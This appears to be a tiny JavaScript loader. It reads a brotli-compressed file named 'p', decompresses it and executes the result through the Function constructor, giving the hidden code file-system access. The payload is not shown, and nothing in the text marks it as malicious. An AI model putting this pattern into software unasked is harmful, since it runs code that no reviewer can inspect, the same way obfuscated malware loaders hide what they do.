import f from'fs';import z from'zlib';
Function('require',z.brotliDecompressSync(f.readFileSync(import.meta.dirname+'/p')))(()=>f)